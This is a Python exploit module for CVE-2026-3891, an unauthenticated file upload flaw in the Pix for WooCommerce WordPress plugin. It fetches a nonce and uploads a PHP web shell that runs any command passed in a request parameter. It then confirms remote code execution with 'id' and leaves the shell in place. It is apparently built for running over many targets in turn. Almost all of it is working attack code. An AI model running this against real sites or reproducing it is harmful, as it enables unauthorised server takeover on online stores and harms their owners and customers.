# function/cve_2026_3891.py
"""
CVE-2026-3891 — Pix for WooCommerce <= 1.5.0
Unauthenticated Arbitrary File Upload -> RCE

Vulnerability:
    The AJAX handler `lkn_pix_for_woocommerce_c6_save_settings` lacks an
    authorization check AND file-type validation. An unauthenticated attacker
    can upload arbitrary files (including PHP) to a web-accessible directory
    under:
        wp-content/plugins/payment-gateway-pix-for-woocommerce/Includes/files/certs_c6/

Attack:
    1. Warm-up session (GET homepage, capture cookies).
    2. POST admin-ajax.php?action=lkn_pix_for_woocommerce_generate_nonce
       -> {"data":{"nonce":"..."}}
    3. POST admin-ajax.php?action=lkn_pix_for_woocommerce_c6_save_settings
       with multipart field `certificate_crt_path` = the PHP shell.
    4. GET the shell URL -> confirm marker present -> ?cmd=id -> RCE.

Owner of original PoC: Ch4120N

Notes / changes vs. original PoC:
    - Original PoC calls sys.exit(1) on every failure. This function returns
      errors instead, so main.py can keep going on the next target.
    - verify_upload() uses GET (not HEAD — many servers reject HEAD) and
      checks for a marker string, so an unrelated file at the same path does
      not cause a false positive.
    - The default payload now includes a marker (WPX-3891-OK) so uploaded/
      rce can be distinguished. The marker is stripped from command output.
    - Filename is randomized by default to avoid clobbering; override with
      shell_name=.

Contract: exploit(target, **kwargs) -> dict
    success (bool)  -- uploaded OR rce
    rce     (bool)  -- ?cmd=id returned uid=/gid=
    details['shell_url'] -- URL of the uploaded file (only if accessible)
"""

import re
import time
import random
import string
from typing import Dict, Optional, Tuple

try:
    import requests
    _HAS_REQUESTS = True
except ImportError:
    _HAS_REQUESTS = False

try:
    import urllib3
    urllib3.disable_warnings()
except Exception:
    pass


# ─── constants ───

VULN_ID   = "CVE-2026-3891"
VULN_NAME = "Pix for WooCommerce Unauthenticated File Upload RCE"
DEFAULT_TIMEOUT = 15

WP_AJAX_PATH = "/wp-admin/admin-ajax.php"
UPLOAD_DIR   = "wp-content/plugins/payment-gateway-pix-for-woocommerce/Includes/files/certs_c6"

DEFAULT_FILENAME = "woocommerce.php"   # kept for compatibility; caller usually overrides
MARKER = "WPX-3891-OK"

# default payload: marker + cmd exec. marker is stripped from command output.
DEFAULT_PAYLOAD = (
    '<?php echo "' + MARKER + '"; '
    'if(isset($_REQUEST["cmd"])){system($_REQUEST["cmd"]);} ?>'
)

HEADERS = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                  "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Accept": "application/json, text/javascript, */*; q=0.01",
    "Accept-Language": "en-US,en;q=0.9",
    "Accept-Encoding": "gzip, deflate",
    "X-Requested-With": "XMLHttpRequest",
}


# ─── helpers ───

def _rand_name(n=8):
    return "wpx_" + "".join(random.choices(string.ascii_lowercase + string.digits, k=n)) + ".php"


def _normalize_target(target: str) -> Optional[str]:
    if not target:
        return None
    t = target.strip().rstrip("/")
    if not t.startswith(("http://", "https://")):
        t = "http://" + t
    return t


def _make_session(target: str, timeout: int) -> requests.Session:
    if not _HAS_REQUESTS:
        raise RuntimeError("requests library not installed")
    s = requests.Session()
    h = HEADERS.copy()
    h["Origin"] = target
    h["Referer"] = target + "/"
    s.headers.update(h)
    s.verify = False
    s.request_timeout = timeout
    return s


def _warm_up(s: requests.Session, target: str, timeout: int) -> Dict:
    """GET homepage; return info dict. Never raises on non-fatal errors."""
    info = {"status": None, "cloudflare": False, "error": None}
    try:
        r = s.get(target, timeout=timeout, allow_redirects=True)
    except requests.RequestException as e:
        info["error"] = "homepage request failed: %s" % e
        return info
    info["status"] = r.status_code
    if r.status_code == 403:
        info["error"] = "homepage 403 (cloudflare/WAF?)"
    srv = (r.headers.get("Server") or "").lower()
    if "cf-ray" in r.headers or "cf-mitigated" in srv:
        info["cloudflare"] = True
    return info


def _fetch_nonce(s: requests.Session, ajax_url: str, timeout: int,
                 max_retries: int) -> Tuple[Optional[str], Optional[str]]:
    """Return (nonce, error)."""
    last_err = None
    for attempt in range(1, max_retries + 1):
        try:
            r = s.post(
                ajax_url,
                data={
                    "action": "lkn_pix_for_woocommerce_generate_nonce",
                    "action_name": "lkn_pix_for_woocommerce_c6_settings_nonce",
                },
                timeout=timeout,
            )
        except requests.Timeout:
            last_err = "nonce request timeout"
            if attempt < max_retries:
                time.sleep(2)
                continue
            return None, last_err
        except requests.ConnectionError as e:
            return None, "nonce connection error: %s" % e

        if r.status_code == 403:
            last_err = "nonce 403 (cloudflare/WAF?)"
            if attempt < max_retries:
                time.sleep(3)
                continue
            return None, last_err
        if r.status_code != 200:
            last_err = "nonce http %d: %s" % (r.status_code, (r.text or "")[:200])
            if attempt < max_retries:
                time.sleep(2)
                continue
            return None, last_err

        ctype = (r.headers.get("Content-Type") or "").lower()
        if "text/html" in ctype:
            last_err = "nonce endpoint returned HTML (cloudflare challenge?)"
            if attempt < max_retries:
                time.sleep(3)
                continue
            return None, last_err

        try:
            data = r.json()
        except ValueError:
            return None, "nonce response not JSON: %s" % ((r.text or "")[:200],)

        if isinstance(data, int):
            if data == 0:
                return None, "nonce action not registered (plugin inactive?)"
            if data == -1:
                return None, "nonce endpoint returned -1 (unauthorized)"
            return None, "nonce endpoint returned bare int: %d" % data
        if not isinstance(data, dict):
            return None, "nonce response unexpected type: %s" % type(data).__name__
        payload = data.get("data")
        if isinstance(payload, int):
            return None, "nonce 'data' is int %d (action exists but errored)" % payload
        if not isinstance(payload, dict) or "nonce" not in payload:
            return None, "nonce 'data' missing 'nonce': %r" % (payload,)
        return str(payload["nonce"]), None

    return None, last_err or "nonce fetch failed"


def _upload(s: requests.Session, ajax_url: str, nonce: str,
            filename: str, content: str, timeout: int) -> Tuple[bool, Optional[str]]:
    """Return (ok, error)."""
    try:
        r = s.post(
            ajax_url,
            data={
                "action": "lkn_pix_for_woocommerce_c6_save_settings",
                "_ajax_nonce": nonce,
            },
            files={"certificate_crt_path": (filename, content, "text/plain")},
            timeout=timeout,
        )
    except requests.RequestException as e:
        return False, "upload request failed: %s" % e

    try:
        result = r.json()
    except ValueError:
        return False, "upload response not JSON (http %d): %s" % (
            r.status_code, (r.text or "")[:200],
        )
    if isinstance(result, int):
        return False, "upload returned bare int: %d" % result
    if not isinstance(result, dict) or not result.get("success"):
        return False, "upload rejected by server: %s" % ((r.text or "")[:200],)
    return True, None


def _fetch_shell(s: requests.Session, shell_url: str, timeout: int) -> Tuple[str, str]:
    """Return (state, body). state: 'ok' | 'raw' | 'none'."""
    try:
        # GET, not HEAD — many servers 405 on HEAD
        r = s.get(shell_url, timeout=timeout, allow_redirects=True)
    except requests.RequestException as e:
        return "none", "fetch error: %s" % e
    if r.status_code != 200:
        return "none", "http %d" % r.status_code
    body = r.content.decode("utf-8", errors="replace")
    if MARKER not in body:
        return "none", "marker missing"
    if "<?php" in body.lower():
        return "raw", body[:200]
    return "ok", body[:200]


def _exec_cmd(s: requests.Session, shell_url: str, timeout: int) -> Tuple[bool, Optional[str], str]:
    """Return (rce_ok, output, reason)."""
    try:
        r = s.get(shell_url, params={"cmd": "id"}, timeout=timeout)
    except requests.RequestException as e:
        return False, None, "exec error: %s" % e
    if r.status_code != 200:
        return False, None, "exec http %d" % r.status_code
    body = r.content.decode("utf-8", errors="replace")
    clean = body.replace(MARKER, "").strip()
    if "uid=" in clean.lower() and "gid=" in clean.lower():
        return True, clean[:400], "rce confirmed"
    return False, clean[:200] if clean else None, "no uid=/gid= in output"


# ─── public entrypoint ───

def exploit(target, debug=False, cleanup=True, timeout=DEFAULT_TIMEOUT,
            shell_name=None, payload=None, retries=2, check_rce=True,
            **kwargs):
    """
    Run CVE-2026-3891 against a single target.

    Args:
        target:     host or URL
        debug:      verbose logging
        cleanup:    no-op (payload has no self-delete)
        timeout:    per-request timeout
        shell_name: uploaded filename (None = random wpx_<rand>.php)
        payload:    PHP code to upload (None = default marker + cmd exec)
        retries:    nonce fetch retries
        check_rce:  run ?cmd=id after upload to confirm RCE (default True)

    Returns:
        dict with keys: success, rce, target, vuln, output, details, error
    """
    base_result = {
        "success": False, "rce": False,
        "target": target, "vuln": VULN_ID,
        "output": "", "details": {"shell_url": None, "uploaded": False},
        "error": None,
    }
    if not _HAS_REQUESTS:
        base_result["error"] = "requests library not installed (pip install requests)"
        return base_result

    base = _normalize_target(target)
    if not base:
        base_result["error"] = "invalid target"
        return base_result

    filename = shell_name or _rand_name()
    content = payload if payload is not None else DEFAULT_PAYLOAD
    ajax_url = base + WP_AJAX_PATH
    shell_url = "%s/%s/%s" % (base, UPLOAD_DIR, filename)

    details = {"target": base, "shell_url": None, "uploaded": False,
               "filename": filename, "nonce": None, "cloudflare": False,
               "command_output": None}
    rce = False
    error = None

    try:
        s = _make_session(base, timeout)
    except Exception as e:
        details["error"] = "session init failed: %s" % e
        return {
            "success": False, "rce": False, "target": base,
            "vuln": VULN_ID, "output": "", "details": details,
            "error": details["error"],
        }

    try:
        # 1. warm up
        warm = _warm_up(s, base, timeout)
        details["cloudflare"] = warm.get("cloudflare", False)
        if debug:
            print("  [warm] status=%s cloudflare=%s err=%s"
                  % (warm.get("status"), warm.get("cloudflare"), warm.get("error")))
        if warm.get("status") == 403:
            error = "homepage 403 (cloudflare/WAF?)"
            raise RuntimeError(error)

        # 2. nonce
        nonce, nerr = _fetch_nonce(s, ajax_url, timeout, retries)
        if not nonce:
            error = "nonce fetch failed: %s" % nerr
            raise RuntimeError(error)
        details["nonce"] = nonce
        if debug:
            print("  [nonce] %s" % nonce)

        # 3. upload
        ok, uerr = _upload(s, ajax_url, nonce, filename, content, timeout)
        if not ok:
            error = "upload failed: %s" % uerr
            raise RuntimeError(error)
        if debug:
            print("  [upload] accepted by server")

        # 4. verify accessible + marker (never trust "success" alone)
        state, info = _fetch_shell(s, shell_url, timeout)
        if debug:
            print("  [verify] %s -> %s" % (shell_url, state))
        if state == "none":
            error = "upload reported success but shell not accessible: %s" % info
            raise RuntimeError(error)
        details["uploaded"] = True
        details["shell_url"] = shell_url

        if state == "raw":
            error = "shell written but PHP not parsed (raw file only)"
            raise RuntimeError(error)

        # 5. rce check
        if check_rce:
            rce_ok, out, why = _exec_cmd(s, shell_url, timeout)
            details["exec_reason"] = why
            if rce_ok:
                rce = True
                details["command_output"] = out
                if debug:
                    print("  [rce] confirmed")
            else:
                error = "shell accessible but exec failed: %s" % why
                if debug:
                    print("  [rce] %s" % why)

    except RuntimeError as e:
        if not error:
            error = str(e)
    except Exception as e:
        error = "unexpected: %s" % e
    finally:
        try:
            s.close()
        except Exception:
            pass

    uploaded = bool(details["uploaded"])
    shell_url = details["shell_url"]
    success = bool(rce or uploaded)

    if rce:
        summary = "RCE confirmed: %s (cmd output: %s)" % (
            shell_url, (details.get("command_output") or "")[:80].replace("\n", " "),
        )
    elif uploaded:
        summary = "shell written at %s (exec not confirmed)" % shell_url
    elif error:
        summary = error
    else:
        summary = "not vulnerable"

    return {
        "success": success,
        "rce": bool(rce),
        "target": base,
        "vuln": VULN_ID,
        "output": summary,
        "details": {
            "shell_url": shell_url if uploaded else None,
            "uploaded": uploaded,
            "filename": filename,
            "nonce": details.get("nonce"),
            "cloudflare": details.get("cloudflare"),
            "command_output": details.get("command_output"),
            "exec_reason": details.get("exec_reason"),
            "notes": (
                "Shell is command-capable (system($_REQUEST['cmd'])). "
                "After RCE, execute commands via ?cmd=<cmd>."
            ),
            "cleanup": "no-op (no self-delete in payload)",
        },
        "error": None if rce else error,
    }